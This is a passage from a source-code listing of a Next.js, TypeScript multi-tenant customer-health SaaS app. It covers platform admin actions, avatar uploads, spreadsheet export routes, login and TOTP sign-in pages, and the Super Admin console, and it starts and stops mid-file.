  db().prepare("UPDATE users SET email = ?, name = ? WHERE id = ?").run(email, name || ctx.user.name, ctx.user.id);
  audit(ctx, "platform", "platform.settings.update", { before, after: { brand_name: brand, brand_domain: domain, superadmin_email: email } }, { tenantId: null });
  revalidatePath("/", "layout");
  return { ok: "Platform settings saved." };
}

/** OBS-0009: the Super Admin deletes a company and all its data now (backup first; type the name to confirm). */
export async function deleteTenantNowAction(tenantId: number, _: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireSuper();
  const t = db().prepare("SELECT * FROM tenants WHERE id = ?").get(tenantId) as Tenant | undefined;
  if (!t) return { error: "Company not found." };
  if (str(fd, "confirm_name") !== t.name) return { error: `Type the company name exactly (${t.name}) to confirm.` };
  const r = purgeTenant(tenantId, { id: ctx.user.id, email: ctx.user.email }, "manual");
  if (!r.ok) return { error: r.error };
  revalidatePath("/platform", "layout");
  redirect(`/platform?deleted=${encodeURIComponent(t.name)}`);
}

/** OBS-0413: the Super Admin lifts a Company Admin's (or any company user's) 15-minute sign-in lock. */
export async function platformUnlockUserAction(tenantId: number, userId: number, _: ActionResult): Promise<ActionResult> {
  const ctx = await requireSuper();
  let u: User;
  try { u = tenantUser(tenantId, userId); } catch (e) { return { error: (e as Error).message }; }
  const lifted = clearSignInLock(u.email);
  if (lifted) audit(ctx, "platform", "user.unlock", { email: u.email }, { tenantId });
  revalidatePath(`/platform/tenants/${tenantId}`);
  return { ok: lifted ? `${u.name} can sign in again.` : `${u.name} was not locked.` };
}
```

### app/actions/profile.ts

115 lines

```ts
"use server";
import { revalidatePath } from "next/cache";
import crypto from "node:crypto";
import fs from "node:fs";
import path from "node:path";
import { db, DATA_DIR } from "@/lib/db";
import { requireCtx, type Ctx } from "@/lib/auth";
import { fieldLengthError } from "@/lib/text-input";
import { audit } from "@/lib/audit";
import { normalizeCountry } from "@/lib/countries";
import { AVATAR_MAX_BYTES, GENDERS, UPLOAD_FILE_RE, UPLOAD_PREFIX, isPresetAvatar } from "@/lib/avatars";
import type { ActionResult } from "@/lib/types";
import { todayIn } from "@/lib/dates";

export type AvatarResult = { ok?: string; error?: string; url?: string | null } | null;

const str = (fd: FormData, k: string) => String(fd.get(k) ?? "").trim();
const avatarDir = () => path.join(DATA_DIR, "uploads", "avatars");

function scope(ctx: Ctx) {
  return ctx.isSuper ? "platform" as const : "company" as const;
}
function auditOwn(ctx: Ctx, action: string, details: string | Record<string, unknown>) {
  // a Super Admin edits their own (platform) profile: log it on the platform side
  audit(ctx, scope(ctx), action, details, ctx.isSuper ? { tenantId: null } : {});
}

/** Removes the user's previously uploaded file (never presets). */
function removeOldUpload(url: string | null) {
  if (!url?.startsWith(UPLOAD_PREFIX)) return;
  const file = url.slice(UPLOAD_PREFIX.length);
  if (!UPLOAD_FILE_RE.test(file)) return;
  try { fs.rmSync(path.join(avatarDir(), file), { force: true }); } catch { /* already gone */ }
}

function setAvatar(ctx: Ctx, url: string | null) {
  const prev = (db().prepare("SELECT avatar_url FROM users WHERE id = ?").get(ctx.user.id) as { avatar_url: string | null }).avatar_url;
  db().prepare("UPDATE users SET avatar_url = ? WHERE id = ?").run(url, ctx.user.id);
  if (prev !== url) removeOldUpload(prev);
  revalidatePath("/w", "layout");
}

export async function choosePresetAvatarAction(url: string): Promise<AvatarResult> {
  const ctx = await requireCtx();
  if (!isPresetAvatar(url)) return { error: "Unknown avatar." };
  setAvatar(ctx, url);
  auditOwn(ctx, "user.avatar.update", { avatar: url });
  return { ok: "Avatar updated.", url };
}

export async function removeAvatarAction(): Promise<AvatarResult> {
  const ctx = await requireCtx();
  setAvatar(ctx, null);
  auditOwn(ctx, "user.avatar.remove", "Back to initials");
  return { ok: "Photo removed. Your initials are shown instead.", url: null };
}

/** Accepts JPG / PNG / WebP up to 2 MB; the type is checked from the file's own bytes, not its name. */
export async function uploadAvatarAction(fd: FormData): Promise<AvatarResult> {
  const ctx = await requireCtx();
  const file = fd.get("photo");
  if (!(file instanceof File) || file.size === 0) return { error: "Choose an image file." };
  if (file.size > AVATAR_MAX_BYTES) return { error: "That image is larger than 2 MB." };
  const buf = Buffer.from(await file.arrayBuffer());
  const ext =
    buf[0] === 0xff && buf[1] === 0xd8 && buf[2] === 0xff ? "jpg"
    : buf.subarray(0, 8).equals(Buffer.from([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a])) ? "png"
    : buf.subarray(0, 4).toString("latin1") === "RIFF" && buf.subarray(8, 12).toString("latin1") === "WEBP" ? "webp"
    : null;
  if (!ext) return { error: "Only JPG, PNG or WebP images are accepted." };
  fs.mkdirSync(avatarDir(), { recursive: true });
  const name = `u${ctx.user.id}-${crypto.randomBytes(8).toString("hex")}.${ext}`;
  fs.writeFileSync(path.join(avatarDir(), name), buf);
  const url = UPLOAD_PREFIX + name;
  setAvatar(ctx, url);
  auditOwn(ctx, "user.avatar.upload", { bytes: buf.length, type: ext });
  return { ok: "Photo uploaded.", url };
}

function isoDate(v: string, label: string, opts: { past?: boolean } = {}): string | null {
  if (!v) return null;
  if (!/^\d{4}-\d{2}-\d{2}$/.test(v) || isNaN(Date.parse(v + "T00:00:00Z"))) throw new Error(`${label}: use a valid date.`);
  const y = Number(v.slice(0, 4));
  if (y < 1900 || y > 2100) throw new Error(`${label}: year must be between 1900 and 2100.`);
  if (opts.past && v > todayIn()) throw new Error(`${label} cannot be in the future.`);
  return v;
}

/** The signed-in user's own personal & employment details. Reporting manager stays admin-managed. */
export async function updateOwnProfileAction(_: ActionResult, fd: FormData): Promise<ActionResult> {
  { const tooLong = fieldLengthError(fd); if (tooLong) return { error: tooLong }; } // H4: no oversized text
  const ctx = await requireCtx();
  const u = ctx.user;
  try {
    const designation = str(fd, "designation").slice(0, 100) || null;
    const joining = isoDate(str(fd, "joining_date"), "Joining date");
    const dob = isoDate(str(fd, "date_of_birth"), "Date of birth", { past: true });
    const genderRaw = str(fd, "gender");
    const gender = genderRaw ? (GENDERS as readonly string[]).find((g) => g === genderRaw) ?? null : null;
    if (genderRaw && !gender) throw new Error("Pick a gender option from the list.");
    const country = normalizeCountry(str(fd, "country"));
    if (str(fd, "country") && !country) throw new Error("Pick a country from the list.");
    db().prepare("UPDATE users SET designation = ?, joining_date = ?, date_of_birth = ?, gender = ?, country = ? WHERE id = ?")
      .run(designation, joining, dob, gender, country, u.id);
    const changed = ([["designation", u.designation, designation], ["joining_date", u.joining_date, joining], ["date_of_birth", u.date_of_birth, dob], ["gender", u.gender, gender], ["country", u.country, country]] as const)
      .filter(([, a, b]) => (a ?? null) !== (b ?? null))
      // date of birth is personal: log that it changed, not the value
      .map(([k, a, b]) => (k === "date_of_birth" ? [k, "updated"] : [k, `${a ?? "—"} → ${b ?? "—"}`]));
    if (changed.length) auditOwn(ctx, "user.profile.update", { changes: Object.fromEntries(changed) });
  } catch (e) {
    return { error: (e as Error).message };
  }
  revalidatePath("/w", "layout");
  return { ok: "Profile saved." };
}
```

### app/api/accounts/export/route.ts

29 lines

```ts
import { getCtx, type TenantCtx } from "@/lib/auth";
import { scopedAccounts, valuesByAccount } from "@/lib/queries";
import { tenantMetrics } from "@/lib/accounts";
import { rawMetricValue } from "@/lib/metric-utils";
import { safe, stamp, xlsxResponse } from "@/lib/xlsx-server";
import { statusLabel } from "@/lib/status";

export const dynamic = "force-dynamic";

export async function GET(req: Request) {
  const ctx = await getCtx();
  if (!ctx?.tenant) return new Response("Unauthorized", { status: 401 });
  const tctx = ctx as TenantCtx;
  const sp = Object.fromEntries(new URL(req.url).searchParams);
  const rows = scopedAccounts(tctx, sp);
  const metrics = tenantMetrics(tctx.tenant.id);
  const vals = valuesByAccount(tctx.tenant.id, rows.map((r) => r.id));
  const data = rows.map((a) => ({
    "Account Name": a.name, "Account Owner": a.owner_name ?? "", "Business Unit": a.bu_name ?? "", "Renewal Date": a.renewal_date ?? "",
    "Parent Account Name": a.parent_name ?? "", "Child Segment Label": a.child_segment_label ?? "",
    "Hierarchy Type": a.parent_account_id != null ? "Child" : a.child_count > 0 ? "Parent" : "Standalone",
    Status: statusLabel(a.status, ""), Score: a.score ?? "",
    ...Object.fromEntries(metrics.map((m) => {
      const raw = rawMetricValue(m, vals.get(a.id)?.get(m.id));
      return [m.name, raw !== "" && m.format !== "picklist" && m.format !== "boolean" ? Number(raw) : raw];
    })),
  }));
  return xlsxResponse({ Accounts: data }, `${safe(tctx.tenant.name)}-accounts-${stamp()}.xlsx`, { Accounts: ["Account Name"] });
}
```

### app/api/digest/export/route.ts

24 lines

```ts
import { getCtx, type TenantCtx } from "@/lib/auth";
import { buildDigest, digestSheets } from "@/lib/digest";
import { csvResponse, safe, stamp, xlsxResponse } from "@/lib/xlsx-server";

export const dynamic = "force-dynamic";

export async function GET(req: Request) {
  const ctx = await getCtx();
  if (!ctx?.tenant) return new Response("Unauthorized", { status: 401 });
  const tctx = ctx as TenantCtx;
  const format = new URL(req.url).searchParams.get("format") === "csv" ? "csv" : "xlsx";
  const sheets = digestSheets(buildDigest(tctx));
  const base = `${safe(tctx.tenant.name)}-digest-${stamp()}`;
  if (format === "csv") {
    const rows = Object.entries(sheets).flatMap(([section, rs]) => rs.map((r) => ({ Section: section, ...r })));
    return csvResponse(rows, `${base}.csv`);
  }
  return xlsxResponse(sheets, `${base}.xlsx`, {
    "Risks & Score Drops": ["Account", "Owner", "Status", "Score"],
    "Open Alerts": ["Account", "Owner", "Severity", "Status", "Alert", "Recommended action"],
    "Upcoming Renewals": ["Account", "Owner", "Renewal Date"],
    "Stale Manual Fields": ["Account", "Owner", "Field", "Last updated"],
  });
}
```

### app/api/template/route.ts

36 lines

```ts
import { getCtx, type TenantCtx } from "@/lib/auth";
import { tenantMetrics } from "@/lib/accounts";
import { lookups } from "@/lib/queries";
import { FORMAT_LABEL, metricOptions } from "@/lib/metric-utils";
import { safe, stamp, xlsxResponse } from "@/lib/xlsx-server";

export const dynamic = "force-dynamic";

export async function GET() {
  const ctx = await getCtx();
  if (!ctx?.tenant || !ctx.isAdmin) return new Response("Unauthorized", { status: 401 });
  const t = (ctx as TenantCtx).tenant;
  const metrics = tenantMetrics(t.id);
  const { users, bus } = lookups(t.id);
  const header = ["Account Name", "Account Owner", "Business Unit", "Renewal Date", "Parent Account Name", "Child Segment Label", ...metrics.map((m) => m.name)];
  const example = [
    "(delete this row) Example Account", users.find((u) => u.status === "active")?.email ?? "owner@company.com", bus[0]?.name ?? "", "2027-03-31", "", "",
    ...metrics.map((m) => m.format === "picklist" ? metricOptions(m)[0] ?? "" : m.format === "boolean" ? "Yes" : m.format === "percent" ? 65 : m.format === "currency" ? 120000 : 10),
  ];
  const guide: unknown[][] = [
    ["Column", "Format / Unit", "Allowed values / notes", "Direction", "Editable by"],
    ["Account Name", "Text", "Required. Existing accounts are matched by name and updated.", "", ""],
    ["Account Owner", "Email or full name", "Must match an active user (see Users sheet).", "", ""],
    ["Business Unit", "Text (your internal team)", bus.map((b) => b.name).join(", ") || "Define units in Roles & Business Units", "", ""],
    ["Renewal Date", "Date (YYYY-MM-DD)", "", "", ""],
    ["Parent Account Name", "Text (optional)", "Customer hierarchy: name of this account's Parent account (another row in the file or an existing account). Leave blank for top-level / standalone accounts. A new child with no owner inherits the parent's CSM.", "", ""],
    ["Child Segment Label", "Text (optional)", "The child's slice of the parent, e.g. Germany, North, Automobile.", "", ""],
    ...metrics.map((m) => [
      m.name, FORMAT_LABEL[m.format],
      m.format === "picklist" ? metricOptions(m).join(" | ") : m.format === "boolean" ? "Yes | No" : m.format === "percent" ? "0–100 (e.g. 45 or 45%)" : m.format === "currency" ? "Number, e.g. 120000" : "Number",
      m.direction === "higher" ? "Higher is better" : "Lower is better", m.editable_by === "csm" ? "CSM & Manager" : "Import / Admin",
    ]),
  ];
  const usersSheet: unknown[][] = [["Name", "Email"], ...users.filter((u) => u.status === "active").map((u) => [u.name, u.email])];
  return xlsxResponse({ Accounts: [header, example], Guide: guide, Users: usersSheet }, `${safe(t.name)}-import-template-${stamp()}.xlsx`);
}
```

### app/globals.css

42 lines

```css
@import "tailwindcss";

@utility input { @apply w-full rounded-md border border-slate-300 bg-white px-3 py-1.5 text-sm text-slate-900 shadow-sm focus:border-indigo-500 focus:outline-none focus:ring-1 focus:ring-indigo-500 disabled:bg-slate-100; }
@utility label { @apply mb-1 block text-xs font-medium uppercase tracking-wide text-slate-500; }
@utility btn { @apply inline-flex items-center justify-center gap-1 rounded-md px-3 py-1.5 text-sm font-medium shadow-sm transition disabled:cursor-not-allowed disabled:opacity-50; }
@utility btn-primary { @apply btn bg-indigo-600 text-white hover:bg-indigo-500; }
@utility btn-secondary { @apply btn border border-slate-300 bg-white text-slate-700 hover:bg-slate-50; }
@utility btn-danger { @apply btn bg-rose-600 text-white hover:bg-rose-500; }
@utility btn-ghost { @apply btn shadow-none text-slate-600 hover:bg-slate-100; }
@utility card { @apply rounded-lg border border-slate-200 bg-white p-5 shadow-sm; }
@utility h1 { @apply text-xl font-semibold text-slate-900; }
@utility h2 { @apply text-base font-semibold text-slate-900; }
@utility muted { @apply text-sm text-slate-500; }
@utility link { @apply text-indigo-600 hover:underline; }
@utility print-only { @apply hidden; }

/* OBS-0006: a red * after the label of every field the form requires (driven by the input's `required`) */
.label:has(+ :is(input, select, textarea):required)::after,
.label:has(+ * :is(input, select, textarea):required)::after,
label:has(+ :is(input, select, textarea):required)::after {
  content: " *";
  color: #e11d48;
  font-weight: 600;
}

/* Dashboard "Export to PDF": the browser's print-to-PDF with app chrome removed */
@media print {
  @page { size: A4 landscape; margin: 12mm; }
  html, body { background: #fff !important; }
  * { -webkit-print-color-adjust: exact; print-color-adjust: exact; }
  .no-print { display: none !important; }
  .print-only { display: block !important; }
  main { padding: 0 !important; }
  .card { box-shadow: none !important; break-inside: avoid; }
  .print-break-avoid { break-inside: avoid; }
}

@utility table {
  @apply w-full text-left text-sm;
  & th { @apply border-b border-slate-200 bg-slate-50 px-3 py-2 text-xs font-semibold uppercase tracking-wide text-slate-500; }
  & td { @apply border-b border-slate-100 px-3 py-2 align-top; }
}
```

### app/layout.tsx

16 lines

```tsx
import "./globals.css";
import type { Metadata } from "next";
import { db } from "@/lib/db";

export async function generateMetadata(): Promise<Metadata> {
  const s = db().prepare("SELECT brand_name FROM platform_settings WHERE id = 1").get() as { brand_name: string };
  return { title: `${s.brand_name} — Customer Health` };
}

export default function RootLayout({ children }: { children: React.ReactNode }) {
  return (
    <html lang="en">
      <body className="min-h-screen bg-slate-50 text-slate-800 antialiased">{children}</body>
    </html>
  );
}
```

### app/login/login-form.tsx

36 lines

```tsx
"use client";
import { useActionState, useEffect, useState } from "react";
import { loginAction, type LoginResult } from "@/app/actions/auth";

export function LoginForm() {
  const [state, formAction, pending] = useActionState<LoginResult, FormData>(loginAction, null);
  const [email, setEmail] = useState("");
  const redirectTo = state?.redirectTo;

  useEffect(() => {
    // Hard navigation: the session cookie set by the action is sent on this very request.
    if (redirectTo) window.location.replace(redirectTo);
  }, [redirectTo]);

  const busy = pending || !!redirectTo;
  return (
    <form action={formAction} className="space-y-4">
      <div>
        <label className="label" htmlFor="email">Email</label>
        {/* controlled so React's post-action form reset doesn't wipe it after a failed attempt */}
        <input id="email" name="email" type="email" required className="input" autoComplete="username"
          value={email} onChange={(e) => setEmail(e.target.value)} />
      </div>
      <div>
        <label className="label" htmlFor="password">Password</label>
        <input id="password" name="password" type="password" required className="input" autoComplete="current-password" />
      </div>
      {state?.error && !pending && (
        <p role="alert" className="rounded-md border border-rose-200 bg-rose-50 px-3 py-2 text-sm text-rose-700">{state.error}</p>
      )}
      <button type="submit" className="btn-primary w-full" disabled={busy}>
        {pending ? "Signing in…" : redirectTo ? "Redirecting…" : "Sign in"}
      </button>
    </form>
  );
}
```

### app/login/page.tsx

36 lines

```tsx
import { headers } from "next/headers";
import { redirect } from "next/navigation";
import { getCtx } from "@/lib/auth";
import { db } from "@/lib/db";
import { BrandLogo } from "@/components/BrandLogo";
import { LoginForm } from "./login-form";

export const dynamic = "force-dynamic";

export default async function LoginPage({ searchParams }: { searchParams: Promise<{ reason?: string | string[] }> }) {
  // Already signed in -> skip the form. Not while re-rendering for the sign-in Server Action itself:
  // a redirect thrown from that re-render races the form's own navigation (the old "Signing in…" hang).
  const isActionRender = (await headers()).has("next-action");
  const ctx = isActionRender ? null : await getCtx();
  if (ctx) redirect(ctx.isSuper && !ctx.impersonating ? "/platform" : "/w");
  const { reason } = await searchParams;
  const expired = reason === "session_expired";
  const s = db().prepare("SELECT brand_name FROM platform_settings WHERE id = 1").get() as { brand_name: string };
  return (
    <div className="flex min-h-screen items-center justify-center bg-gradient-to-br from-slate-900 to-indigo-900 p-4">
      <div className="w-full max-w-sm rounded-xl bg-white p-8 shadow-2xl">
        <div className="mb-6 text-center">
          <BrandLogo size={56} radius={12} title="" className="mx-auto mb-3 block shadow-md" />
          <h1 className="text-xl font-semibold">{s.brand_name}</h1>
          <p className="muted">Customer health &amp; early warning</p>
        </div>
        {expired && (
          <div role="status" className="mb-4 rounded-md border border-amber-300 bg-amber-50 px-3 py-2 text-sm text-amber-900">
            Your session has expired after 10 minutes of inactivity. Please sign in again.
          </div>
        )}
        <LoginForm />
      </div>
    </div>
  );
}
```

### app/mfa/mfa-form.tsx

27 lines

```tsx
"use client";
import { useActionState, useEffect } from "react";
import { verifyMfaAction, type StepResult } from "@/app/actions/auth";

export function MfaForm() {
  const [state, formAction, pending] = useActionState<StepResult, FormData>(verifyMfaAction, null);
  const redirectTo = state?.redirectTo;
  useEffect(() => {
    if (redirectTo) window.location.replace(redirectTo);
  }, [redirectTo]);
  const busy = pending || !!redirectTo;
  return (
    <form action={formAction} className="space-y-4">
      <div>
        <label className="label" htmlFor="code">6-digit code</label>
        <input id="code" name="code" inputMode="numeric" pattern="[0-9 ]{6,7}" maxLength={7} required autoFocus
          className="input text-center font-mono text-lg tracking-widest" autoComplete="one-time-code" />
      </div>
      {state?.error && !pending && (
        <p role="alert" className="rounded-md border border-rose-200 bg-rose-50 px-3 py-2 text-sm text-rose-700">{state.error}</p>
      )}
      <button type="submit" className="btn-primary w-full" disabled={busy}>
        {pending ? "Checking…" : redirectTo ? "Redirecting…" : "Verify and continue"}
      </button>
    </form>
  );
}
```

### app/mfa/page.tsx

59 lines

```tsx
import { redirect } from "next/navigation";
import { getPendingSession } from "@/lib/auth";
import { db } from "@/lib/db";
import { newTotpSecret, otpauthUri } from "@/lib/totp";
import { BrandLogo } from "@/components/BrandLogo";
import { MfaForm } from "./mfa-form";

export const dynamic = "force-dynamic";

/**
 * Super Admin second sign-in step. First time: shows a new authenticator key to add to an app, and the
 * first code confirms it. After that: only asks for the current code (the key is never shown again).
 */
export default async function MfaPage() {
  const pending = await getPendingSession("mfa");
  if (!pending) redirect("/login");
  const u = db().prepare("SELECT email, mfa_secret, mfa_enabled FROM users WHERE id = ?").get(pending.user.id) as
    { email: string; mfa_secret: string | null; mfa_enabled: number };
  let secret = u.mfa_secret;
  const enrolling = !u.mfa_enabled;
  if (enrolling && !secret) {
    secret = newTotpSecret();
    db().prepare("UPDATE users SET mfa_secret = ?, mfa_last_step = NULL WHERE id = ? AND mfa_enabled = 0").run(secret, pending.user.id);
  }
  const brand = (db().prepare("SELECT brand_name FROM platform_settings WHERE id = 1").get() as { brand_name: string }).brand_name;
  return (
    <div className="flex min-h-screen items-center justify-center bg-gradient-to-br from-slate-900 to-indigo-900 p-4">
      <div className="w-full max-w-md rounded-xl bg-white p-8 shadow-2xl">
        <div className="mb-6 text-center">
          <BrandLogo size={48} radius={10} title="" className="mx-auto mb-3 block shadow-md" />
          <h1 className="text-xl font-semibold">{enrolling ? "Set up your authenticator app" : "Enter your sign-in code"}</h1>
          <p className="muted mt-1">
            {enrolling
              ? "The Super Admin account needs a second step at every sign-in. This is shown only once."
              : "Open your authenticator app and enter the 6-digit code for this account."}
          </p>
        </div>
        {enrolling && secret && (
          <div className="mb-5 space-y-3 text-sm">
            <ol className="list-decimal space-y-1 pl-5 text-slate-700">
              <li>Open Google Authenticator, Microsoft Authenticator, 1Password or a similar app.</li>
              <li>Choose <strong>Add account</strong>, then <strong>Enter a setup key</strong> (time-based).</li>
              <li>Account: <strong>{u.email}</strong>. Key:</li>
            </ol>
            <div className="select-all rounded-md border border-slate-200 bg-slate-50 px-3 py-2 text-center font-mono text-base tracking-wider"
              data-mfa-secret={secret}>
              {secret.match(/.{1,4}/g)!.join(" ")}
            </div>
            <p className="text-xs text-slate-500">
              On a phone with the app installed you can also open this link: <a className="break-all text-indigo-700 underline" href={otpauthUri(secret, u.email, brand)}>add to authenticator</a>.
              Then type the code the app shows to finish.
            </p>
          </div>
        )}
        <MfaForm />
      </div>
    </div>
  );
}
```

### app/page.tsx

10 lines

```tsx
import { redirect } from "next/navigation";
import { requireCtx } from "@/lib/auth";

export const dynamic = "force-dynamic";

export default async function Home() {
  const ctx = await requireCtx();
  if (ctx.isSuper && !ctx.impersonating) redirect("/platform");
  redirect("/w");
}
```

### app/platform/audit/page.tsx

30 lines

```tsx
import { db } from "@/lib/db";
import { PageHeader } from "@/components/ui";
import { FilterBar } from "@/components/filter-bar";
import { AuditTable, type AuditRow } from "@/components/audit-table";

export default async function PlatformAudit({ searchParams }: { searchParams: Promise<{ tenant?: string; q?: string }> }) {
  const sp = await searchParams;
  const tenants = db().prepare("SELECT id, name FROM tenants ORDER BY name").all() as { id: number; name: string }[];
  const where = ["(l.scope = 'platform' OR l.via_impersonation = 1)"];
  const params: (string | number)[] = [];
  if (sp.tenant) { where.push("l.tenant_id = ?"); params.push(Number(sp.tenant)); }
  if (sp.q) { where.push("(l.action LIKE ? OR l.details LIKE ?)"); params.push(`%${sp.q}%`, `%${sp.q}%`); }
  const rows = db().prepare(
    `SELECT l.*, t.name tenant_name FROM audit_log l LEFT JOIN tenants t ON t.id = l.tenant_id
     WHERE ${where.join(" AND ")} ORDER BY l.id DESC LIMIT 500`
  ).all(...params) as AuditRow[];
  return (
    <div className="max-w-6xl">
      <PageHeader title="Platform Audit Log" subtitle="Every Super Admin action, including actions taken while inspecting a company workspace (latest 500)." />
      <FilterBar active={!!(sp.tenant || sp.q)} clearHref="/platform/audit">
        <select name="tenant" defaultValue={sp.tenant ?? ""} className="input w-56" aria-label="Company">
          <option value="">All companies</option>
          {tenants.map((t) => <option key={t.id} value={t.id}>{t.name}</option>)}
        </select>
        <input name="q" defaultValue={sp.q ?? ""} placeholder="Search action or details" className="input w-64" aria-label="Search action or details" />
      </FilterBar>
      <AuditTable rows={rows} showTenant showAccount={false} />
    </div>
  );
}
```

### app/platform/layout.tsx

35 lines

```tsx
import Link from "next/link";
import { requireSuper } from "@/lib/auth";
import { db } from "@/lib/db";
import { NavLink } from "@/components/nav-link";
import { BrandLogo } from "@/components/BrandLogo";
import { logoutAction } from "@/app/actions/auth";

export const dynamic = "force-dynamic";

export default async function PlatformLayout({ children }: { children: React.ReactNode }) {
  const ctx = await requireSuper();
  const s = db().prepare("SELECT brand_name, brand_domain FROM platform_settings WHERE id = 1").get() as { brand_name: string; brand_domain: string };
  return (
    <div className="flex min-h-screen">
      <aside className="w-60 shrink-0 border-r border-slate-200 bg-white p-4">
        <Link href="/platform" className="mb-1 flex items-center gap-2">
          <BrandLogo size={32} radius={6} title="" />
          <span className="font-semibold">{s.brand_name}</span>
        </Link>
        <p className="mb-5 pl-10 text-xs text-slate-400">Platform Console · {s.brand_domain}</p>
        <nav className="space-y-1">
          <NavLink href="/platform" exact>Companies</NavLink>
          <NavLink href="/platform/audit">Platform Audit Log</NavLink>
          <NavLink href="/platform/settings">Platform Settings</NavLink>
        </nav>
        <div className="mt-8 border-t border-slate-100 pt-4 text-xs text-slate-500">
          <div className="font-medium text-slate-700">{ctx.user.name}</div>
          <div className="truncate">{ctx.user.email}</div>
          <form action={logoutAction} className="mt-2"><button className="link text-xs">Sign out</button></form>
        </div>
      </aside>
      <main className="min-w-0 flex-1 p-8">{children}</main>
    </div>
  );
}
```

### app/platform/page.tsx

72 lines

```tsx
import Link from "next/link";
import { db } from "@/lib/db";
import { PageHeader, Pill, Empty, fmtDate } from "@/components/ui";
import { ActionForm, PasswordInput, Submit } from "@/components/forms";
import { createTenantAction } from "@/app/actions/platform";
import type { Tenant } from "@/lib/types";
import { PLAN_TIERS } from "@/lib/constants";
import { PlanSeatFields } from "@/components/plan-seat-fields";
import { deletionDue } from "@/lib/retention";



export default async function PlatformHome({ searchParams }: { searchParams: Promise<{ deleted?: string }> }) {
  const { deleted } = await searchParams;
  const tenants = db().prepare(
    `SELECT t.*,
      (SELECT COUNT(*) FROM users u WHERE u.tenant_id = t.id AND u.status = 'active') AS seats_used,
      (SELECT COUNT(*) FROM accounts a WHERE a.tenant_id = t.id) AS accounts,
      (SELECT group_concat(email, ', ') FROM users u WHERE u.tenant_id = t.id AND u.is_company_admin = 1) AS admins
     FROM tenants t ORDER BY t.created_at DESC`
  ).all() as (Tenant & { seats_used: number; accounts: number; admins: string | null })[];

  return (
    <div className="max-w-6xl">
      <PageHeader title="Companies" subtitle="Onboard, configure, suspend and inspect customer workspaces." />
      {deleted && (
        <div role="status" className="mb-6 rounded-md border border-emerald-200 bg-emerald-50 px-4 py-3 text-sm text-emerald-900">
          <strong>{deleted}</strong> and all its data were deleted. A backup taken just before is in the archives folder (see the Platform Audit Log).
        </div>
      )}
      <div className="card mb-6">
        <h2 className="h2 mb-3">Onboard a new company</h2>
        <ActionForm action={createTenantAction} resetOnSuccess className="grid grid-cols-1 gap-3 md:grid-cols-6">
          <div className="md:col-span-2"><label className="label">Company name</label><input name="name" required className="input" /></div>
          <PlanSeatFields plans={PLAN_TIERS} plan="Starter" seats={1} idPrefix="new" />
          <div className="md:col-span-2"><label className="label" htmlFor="new-retention">Delete data after suspended for (days)</label>
            <input id="new-retention" name="retention_days" type="number" min={1} max={3650} defaultValue={30} className="input" />
            <p className="mt-1 text-xs text-slate-500">As agreed with the client. Blank = keep until you delete it.</p></div>
          <div className="md:col-span-2"><label className="label">Company Admin name</label><input name="admin_name" required className="input" /></div>
          <div className="md:col-span-2"><label className="label">Company Admin email</label><input name="admin_email" type="email" required className="input" /></div>
          <div className="md:col-span-2"><PasswordInput name="admin_password" label="Initial password (blank = generate)" type="text" optional autoComplete="off" /></div>
          <div className="md:col-span-6"><Submit>Create company</Submit>
            <span className="muted ml-3">A starter metric registry and rule set is created; the Company Admin can change all of it.</span></div>
        </ActionForm>
      </div>

      {tenants.length === 0 ? (
        <Empty>No companies yet. Onboard your first customer above.</Empty>
      ) : (
        <div className="card overflow-x-auto p-0">
          <table className="table">
            <thead><tr><th>Company</th><th>Status</th><th>Plan</th><th>Seats</th><th>Accounts</th><th>Company Admins</th><th>Created</th></tr></thead>
            <tbody>
              {tenants.map((t) => (
                <tr key={t.id}>
                  <td><Link className="link font-medium" href={`/platform/tenants/${t.id}`}>{t.name}</Link><div className="text-xs text-slate-400">{t.slug}</div></td>
                  <td>{t.status === "active" ? <Pill tone="emerald">Active</Pill> : <Pill tone="rose">Suspended</Pill>}
                    {deletionDue(t) && <div className="mt-1 text-xs text-rose-600">Data deleted {fmtDate(deletionDue(t)!)}</div>}</td>
                  <td>{t.plan_tier}</td>
                  <td className={t.seats_used >= t.seat_limit ? "font-semibold text-rose-600" : ""}>{t.seats_used} / {t.seat_limit}</td>
                  <td>{t.accounts}</td>
                  <td className="max-w-xs truncate text-xs">{t.admins ?? "—"}</td>
                  <td className="text-xs">{fmtDate(t.created_at)}</td>
                </tr>
              ))}
            </tbody>
          </table>
        </div>
      )}
    </div>
  );
}
```

### app/platform/settings/page.tsx

35 lines

```tsx
import { db } from "@/lib/db";
import { requireSuper } from "@/lib/auth";
import { PageHeader } from "@/components/ui";
import { ActionForm, PasswordInput, Submit } from "@/components/forms";
import { updatePlatformSettingsAction } from "@/app/actions/platform";
import { changeOwnPasswordAction } from "@/app/actions/auth";

export default async function PlatformSettings() {
  const ctx = await requireSuper();
  const s = db().prepare("SELECT * FROM platform_settings WHERE id = 1").get() as { brand_name: string; brand_domain: string };
  return (
    <div className="max-w-3xl space-y-6">
      <PageHeader title="Platform Settings" subtitle="Rename the product, change the platform domain and your Super Admin login." />
      <div className="card">
        <h2 className="h2 mb-3">Brand &amp; Super Admin identity</h2>
        <ActionForm action={updatePlatformSettingsAction} className="grid gap-3 md:grid-cols-2">
          <div><label className="label">Platform brand name</label><input name="brand_name" defaultValue={s.brand_name} className="input" required /></div>
          <div><label className="label">Platform domain</label><input name="brand_domain" defaultValue={s.brand_domain} className="input" required /></div>
          <div><label className="label">Super Admin name</label><input name="name" defaultValue={ctx.user.name} className="input" required /></div>
          <div><label className="label">Super Admin login email</label><input name="email" type="email" defaultValue={ctx.user.email} className="input" required /></div>
          <div className="md:col-span-2"><Submit>Save settings</Submit></div>
        </ActionForm>
      </div>
      <div className="card">
        <h2 className="h2 mb-3">Change password</h2>
        <ActionForm action={changeOwnPasswordAction} resetOnSuccess className="grid gap-3 md:grid-cols-2">
          <div><label className="label">Current password</label><input name="current" type="password" className="input" required /></div>
          <PasswordInput name="next" label="New password" />
          <div className="md:col-span-2"><Submit>Update password</Submit></div>
        </ActionForm>
      </div>
      <p className="muted">The Super Admin account lives outside every company and cannot be seen, edited, downgraded or deleted by any Company Admin.</p>
    </div>
  );
}
```

### app/platform/tenants/[id]/page.tsx

155 lines

```tsx
import Link from "next/link";
import { notFound } from "next/navigation";
import { db } from "@/lib/db";
import { PageHeader, Pill, fmtDate } from "@/components/ui";
import { ActionForm, Submit, ConfirmSubmit } from "@/components/forms";
import {
